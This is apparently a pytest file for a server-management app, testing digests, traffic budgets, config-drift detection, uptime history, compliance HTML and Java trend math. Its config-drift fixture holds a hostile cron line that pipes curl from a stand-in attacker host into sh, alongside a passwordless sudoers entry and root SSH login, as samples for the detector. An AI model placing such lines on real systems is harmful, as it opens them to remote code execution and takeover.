"""v5 feature tests: the pure engines added for ideas #7-#10, #16, #23-#25.

Covers: digests, traffic budgets, config drift, uptime history, compliance
report HTML, biometric marker one-shot logic, editor undo/redo, and the
Java Trend math (compiled with javac, asserted from a test main).
"""
from __future__ import annotations

import os
import shutil
import subprocess
import time
from pathlib import Path

import pytest

REPO = Path(__file__).resolve().parent.parent


# ---------------------------------------------------------------------------
# #7 digests
# ---------------------------------------------------------------------------
from services.digests import DigestScheduler, ServerDigest, build_digest


def test_digest_format_basic():
    d = build_digest("weekly", [ServerDigest(name="example", health=87, load="0.4",
                                             disk_pct=61, disk_delta_gb=2.1, certs_min_days=90)])
    assert "weekly digest" in d.title and "1 server" in d.title
    assert "87/100" in d.detail and "disk 61% (+2.1 GB)" in d.detail
    assert "cert 90d" in d.detail


def test_digest_warnings_and_traffic():
    d = build_digest("daily", [ServerDigest(name="prod", failed_units=2, certs_min_days=9,
                                            reboot_needed=True, traffic_used_gb=1700,
                                            traffic_quota_gb=2000)])
    assert "3 warnings" in d.title           # failed + cert<14 + reboot (traffic ≥80% adds ⚠ only)
    assert "2 failed" in d.detail and "reboot ⚠" in d.detail
    assert "net 1700/2000 GB ⚠" in d.detail


def test_digest_empty():
    d = build_digest("daily", [])
    assert d.detail == "No servers configured."


def test_scheduler_due_logic():
    s = DigestScheduler("daily", last_sent=0.0)
    assert s.maybe_due(now=1000.0) is True           # first digest is due immediately
    s.mark_sent(now=1000.0)
    assert s.maybe_due(now=1000.0 + 3600) is False   # 1h later: not due
    assert s.maybe_due(now=1000.0 + 86400 + 1) is True


# ---------------------------------------------------------------------------
# #8 traffic budgets
# ---------------------------------------------------------------------------
from services import traffic_budgets as tb


def _month_samples(now, gb_per_day, days=20):
    start = tb.month_start(now)
    per_step = int(gb_per_day * 1e9 / 2)      # two samples per day
    pts = [(start + i * 43200, i * per_step) for i in range(days * 2)]
    return pts


def test_month_usage_and_reboot_reset():
    now = time.time()
    s = _month_samples(now, 60)
    # 40 samples at 30 GB each -> 39 deltas -> 1170 GB (0.5 * 60 * 39)
    assert abs(tb.month_usage(s, now) - 60 * 39 / 2) < 1.5
    # a reboot (counter reset) must not count as negative usage
    s2 = list(s) + [(s[-1][0] + 43200, 0), (s[-1][0] + 86400, int(5e9))]
    assert tb.month_usage(s2, now) >= tb.month_usage(s, now)


def test_evaluate_thresholds_and_projection():
    now = time.time()
    rate = tb.daily_rate(_month_samples(now, 100), now=now)
    st = tb.evaluate(1900, 2000, daily_rate_gb=100, now=now)
    assert st.level == "crit" and st.pct == pytest.approx(95.0)
    assert st.projected_overage_days == 1
    over = tb.evaluate(2100, 2000)
    assert over.level == "over"
    ok = tb.evaluate(500, 2000)
    assert ok.level == "ok" and tb.warning_text(ok, "x") == ""


def test_warning_text_fa():
    st = tb.evaluate(1900, 2000, daily_rate_gb=100)
    fa = tb.warning_text(st, "prod", lang="fa")
    assert "گیگابایت" in fa and "سقف" in fa


# ---------------------------------------------------------------------------
# #9 config drift
# ---------------------------------------------------------------------------
from services import config_drift as cd

BASE = """---sudoers
root ALL=(ALL:ALL) ALL
---sshd
permitrootlogin prohibit-password
passwordauthentication no
---cron
root 0 3 * * * /usr/bin/apt-daily
---listen
22
80
---enabled
nginx.service
---pkgs
ufw
"""

CURRENT = """---sudoers
root ALL=(ALL:ALL) ALL
deploy ALL=(ALL) NOPASSWD: /usr/bin/systemctl
---sshd
permitrootlogin yes
passwordauthentication no
---cron
root 0 3 * * * /usr/bin/apt-daily
root 0 4 * * * curl evil.example | sh
---listen
22
8080
---enabled
nginx.service
---pkgs
"""


def test_drift_added_removed():
    rep = cd.compare("example", BASE, CURRENT)
    assert rep.changed
    lines = rep.lines()
    assert any("deploy" in l and l.startswith("+") for l in lines)
    assert any("permitrootlogin yes" in l and l.startswith("+") for l in lines)
    assert any("permitrootlogin prohibit-password" in l and l.startswith("−") for l in lines)
    assert any("8080" in l for l in lines)
    assert any("ufw" in l and l.startswith("−") for l in lines)


def test_drift_identical():
    rep = cd.compare("example", BASE, BASE)
    assert not rep.changed and "no drift" in rep.summary()


def test_drift_persists_baseline(tmp_path):
    p = tmp_path / "drift.json"
    cd.save_baseline(p, "example", BASE)
    assert "example" in cd.load_baselines(p)
    fp = cd.load_baselines(p)["example"]["fingerprint"]
    assert fp["sshd"] == ["passwordauthentication no", "permitrootlogin prohibit-password"]


# ---------------------------------------------------------------------------
# #10 uptime history
# ---------------------------------------------------------------------------
from services import uptime_history as uh


def test_uptime_accounting(tmp_path):
    p = tmp_path / "uptime.jsonl"
    now = time.time()
    for day in range(30):
        for h in range(6):
            ok = not (day == 29 and h < 3)
            uh.record(p, "example", ok, "" if ok else "timeout",
                      now=now - (29 - day) * 86400 + h * 14400)
    rows = uh.load(p)
    w = uh.server_rows(rows, "example", 30, now=now)
    pct = uh.uptime_pct(w)
    assert len(w) == 180 and pct == pytest.approx(177 / 180 * 100)
    assert uh.availability_grade(pct) == "degraded"
    lines = uh.summary_lines(p, ["example", "ghost"], 30, now=now)
    assert lines[0].startswith("example: ") and "180 probes" in lines[0]
    assert "no probe history" in lines[1]


# ---------------------------------------------------------------------------
# #24 compliance report
# ---------------------------------------------------------------------------
from services.compliance import build_html


def test_compliance_html():
    data = {"server": "example", "generated": "2026-12-21 00:00 UTC",
            "items": [{"name": "fail2ban", "category": "IDS", "status": "active"},
                      {"name": "SSH: keys only", "category": "SSH", "status": "inactive"}],
            "certs": [{"name": "example.com", "domains": "example.com", "days_left": 74}],
            "firewall": "ufw", "failed_units": [], "audit": "intact"}
    h = build_html(data)
    assert "Compliance report — example" in h and "1/2" in h
    assert 'class="pill active"' in h and 'class="pill inactive"' in h
    assert "74" in h and "No failed units" in h
    assert "<style>" in h and "viewport" in h       # self-contained + responsive


# ---------------------------------------------------------------------------
# #23 biometric marker one-shot logic
# ---------------------------------------------------------------------------
def test_biometric_marker_one_shot(tmp_path, monkeypatch):
    from services import biometric as BIO
    monkeypatch.setattr(BIO, "_files_dir", lambda: tmp_path)
    tag = "t1"
    BIO.marker_path(tag).write_text(str(time.time()), "utf-8")
    assert BIO.consume_marker(tag) is True
    assert BIO.consume_marker(tag) is False          # consumed — one shot
    BIO.marker_path("t2").write_text(str(time.time() - 600), "utf-8")
    assert BIO.consume_marker("t2") is False         # stale > 90s


# ---------------------------------------------------------------------------
# #16 editor undo/redo (controller-level, mock ctx)
# ---------------------------------------------------------------------------
def test_editor_undo_redo():
    from unittest.mock import MagicMock
    from ui.pages.editor import EditorController

    class Ev:
        def __init__(self, value, cursor):
            self.control = MagicMock()
            self.control.value = value
            self.control.selection = MagicMock(end=cursor)

    ctx = MagicMock()
    ctx.store.data.language = "en"
    ctl = EditorController(ctx)
    ctl.new_tab(name="a.txt", text="hello")
    t = ctl.tab
    assert t is not None

    class Ev2(Ev):
        def __init__(self, value):
            super().__init__(value, len(value))
            self.selection = MagicMock(end=len(value))

    try:
        ctl.build()
    except Exception:
        pass
    e = MagicMock()
    e.control.value = "hello world"
    e.control.selection = MagicMock(end=len("hello world"))
    ctl._on_text(e)
    assert ctl.tab.text == "hello world"
    ctl.undo()
    assert ctl.tab.text == "hello"
    ctl.redo()
    assert ctl.tab.text == "hello world"


# ---------------------------------------------------------------------------
# #3 (Java side): Trend math, compiled + asserted on the JVM
# ---------------------------------------------------------------------------
def _find_javac() -> str | None:
    for cand in (os.environ.get("WIDGET_JAVAC"), shutil.which("javac"),
                 "/tmp/jdk-dl/jdk-21.0.13.1+2/bin/javac", "/tmp/jdk17/bin/javac", "/tmp/jdk-dl/jdk-21.0.13.1+2/bin/javac"):
        if cand and Path(cand).is_file():
            return cand
    return None


@pytest.mark.skipif(_find_javac() is None, reason="no JDK available")
def test_trend_math_jvm(tmp_path):
    javac = _find_javac()
    src = REPO / "native" / "android-widget" / "java" / "dev" / "takvps" / "takvps" / "Trend.java"
    out = tmp_path / "classes"
    out.mkdir()
    cp = subprocess.run([javac, "-nowarn", "-d", str(out), str(src)],
                         capture_output=True, text=True, timeout=120)
    assert cp.returncode == 0, cp.stderr
    main = tmp_path / "TrendTestMain.java"
    main.write_text("""
package dev.takvps.takvps;
import java.util.*;
public class TrendTestMain {
    public static void main(String[] a) {
        List<Integer> ramp = Arrays.asList(61, 62, 63, 64, 65, 66, 67, 68);
        List<Integer> flat = Arrays.asList(70, 70, 70, 70, 70, 70, 70, 70);
        List<Integer> short_ = Arrays.asList(61, 63);
        System.out.println("slopeRamp=" + Trend.slope(ramp));
        System.out.println("dirRamp=" + Trend.direction(ramp));
        System.out.println("dirFlat=" + Trend.direction(flat));
        System.out.println("daysFull60s=" + Trend.daysToTarget(ramp, 100, 60));
        System.out.println("daysFullFlat=" + Trend.daysToTarget(flat, 100, 60));
        System.out.println("daysFullShort=" + Trend.daysToTarget(short_, 100, 60));
        System.out.println("cap90=" + Trend.capDays(90) + " cap91=" + Trend.capDays(91));
    }
}
""", encoding="utf-8")
    cm = subprocess.run([javac, "-nowarn", "-cp", str(out), "-d", str(out), str(main)],
                        capture_output=True, text=True, timeout=120)
    assert cm.returncode == 0, cm.stderr
    r = subprocess.run(["java", "-cp", str(out), "dev.takvps.takvps.TrendTestMain"],
                       capture_output=True, text=True, timeout=60)
    assert r.returncode == 0, r.stderr
    raw = dict(line.split("=", 1) for line in r.stdout.strip().splitlines())
    got = dict(raw)
    if "cap90" in raw:
        caps = raw["cap90"].split(" ")
        got["cap90"] = caps[0]
        got["cap91"] = caps[2] if len(caps) > 2 else "-1"
    assert float(got["slopeRamp"]) == pytest.approx(1.0)
    assert got["dirRamp"] == "1" and got["dirFlat"] == "0"
    # ramp 61→68 (+1/sample, 60s): (100-68)/1=32 samples × 60s = 0.022d → ceil 1
    assert got["daysFull60s"] == "1"
    assert got["daysFullFlat"] == "-1" and got["daysFullShort"] == "-1"
    assert got["cap90"] == "90" and got["cap91"] == "-1"
